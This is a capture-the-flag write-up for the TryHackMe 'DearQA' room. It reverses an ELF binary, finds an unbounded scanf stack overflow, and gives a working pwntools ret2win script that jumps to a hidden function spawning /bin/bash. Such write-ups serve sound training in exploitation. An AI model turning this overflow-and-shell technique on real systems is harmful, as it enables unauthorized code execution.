---
title: "DearQA"
author_handle: "DearQA"
date: 2026-11-29
platform: "TryHackMe"
difficulty: "Easy"
category: "pwn"
minutes: 30
arch: "x86-64"
format: "ELF"
time: "~30 min"
vuln: ["Stack overflow"]
technique: ["ret2win"]
---

**Goal:** a 64-bit stack buffer overflow — overwrite the saved return address to jump into a hidden `vuln()` that spawns a shell (`ret2win`).

## Recon

The room drops a file ending in `.DearQA`. First, figure out what it actually is:

```bash
file DearQA-1627223337406.DearQA     # ELF 64-bit executable
strings DearQA-1627223337406.DearQA  # references /bin/bash and a "name" prompt
```

Two things stand out: it references `/bin/bash`, and there's a name prompt. Make it executable and run it to see the behavior:

```bash
chmod +x DearQA-1627223337406.DearQA
./DearQA-1627223337406.DearQA        # asks for a name, echoes it back
```

A plain echo on the surface, but the `/bin/bash` string says there's more underneath.

## Ghidra

### `main()` — the bug

```c
void main(void) {
  char local_28[32];              // 32-byte buffer
  ...
  scanf("%s", local_28);          // %s has no length limit -> overflow
}
```

Input goes into `local_28`, a fixed 32-byte buffer, read with `scanf("%s", ...)`. `%s` has no bound, so anything over 32 bytes runs past the buffer into the saved RBP and the return address.

### `vuln()` — the target

One function is defined but never called anywhere in normal flow:

```c
void vuln(void) {
  puts("Brought to you by DearQA");
  execve("/bin/bash", (char **)0x0, (char **)0x0);   // spawns a shell
  return;
}
```

`vuln()` sits at `0x400686`. Being defined but never referenced is the tell — it's there for us to redirect execution into with a return-address overwrite.

That address is fixed and non-randomized, so **no PIE** — I can hardcode it instead of leaking it. And since a plain overflow reaches the return address without the program bailing, there's **no stack canary** guarding the frame.

## Finding the offset

Confirm the overflow crashes it:

```bash
python3 -c "print('A'*50)" | ./DearQA-1627223337406.DearQA   # 50 bytes crashes it
```

Layout from buffer to return address:

| Region | Size |
|---|---|
| `local_28` buffer | 32 bytes |
| Saved RBP | 8 bytes |
| **Return address** | ← target |

So the offset is **32 + 8 = 40 bytes**. Anything after those 40 bytes lands on the value popped into RIP when `main()` returns.

## The exploit

```python
from pwn import *                                 # pwntools API

context.binary = './DearQA-1627223337406.DearQA'  # load the binary
context.arch = 'amd64'                            # 64-bit target

p = process('./DearQA-1627223337406.DearQA')      # run it locally
p = remote('TARGET', 5700)                        # or connect to the remote service

p.recvuntil(b"What's your name: ")                # wait for the name prompt

payload  = b'A' * 40                              # 32-byte buffer + 8-byte saved RBP = 40 bytes padding
payload += p64(0x400686)                          # overwrite return address with vuln()

p.sendline(payload)                               # send the payload as our "name"
p.interactive()                                   # drop into the shell
```

40 bytes of padding fill the buffer and saved RBP, then `vuln()`'s address is packed little-endian onto the return slot. When `main()` returns, execution jumps into `vuln()`, which calls `execve("/bin/bash", ...)`.

## Flag

```bash
python3 exploit.py   # drops into a shell
cat flag.txt
```

Room done.
